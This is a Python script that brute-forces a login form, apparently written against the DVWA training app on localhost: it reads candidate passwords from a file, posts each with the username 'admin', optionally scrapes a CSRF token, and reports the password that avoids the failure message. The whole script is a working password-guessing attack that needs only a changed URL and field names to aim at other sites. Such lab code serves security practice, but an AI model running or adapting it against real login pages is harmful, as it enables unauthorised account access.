import requests
from bs4 import BeautifulSoup

# Variables
login_url = "http://localhost/DVWA/vulnerabilities/brute/?username=admin&password=new_password&Login=Login#"
username = "admin"
password_file = "passwords.txt"
username_field = "username"
password_field = "password"
csrf_field = ""
submit_field = "Login"
failure_message = "Username and/or password incorrect."

# Start a session to maintain cookies
session = requests.Session()

# Read passwords from the file
with open(password_file, "r") as file:
    passwords = file.read().splitlines()

for password in passwords:
    # Fetch the login page to extract the CSRF token (if applicable)
    response = session.get(login_url)
    soup = BeautifulSoup(response.text, "html.parser")

    # Extract the CSRF token if specified
    csrf_token = ""
    if csrf_field:
        csrf_token_input = soup.find("input", {"name": csrf_field})
        if csrf_token_input:
            csrf_token = csrf_token_input["value"]
        else:
            print(f"CSRF token field '{csrf_field}' not found on the page.")
            break

    # Prepare the login data
    login_data = {
        username_field: username,
        password_field: password,
        submit_field: submit_field
    }
    if csrf_field:
        login_data[csrf_field] = csrf_token

    # Send the POST request
    result = session.post(login_url, data=login_data)

    # Check the response for success or failure
    if failure_message not in result.text:
        print(f"Success! Username: {username}, Password: {password}")
        break
    else:
        print(f"Failed attempt with password: {password}")
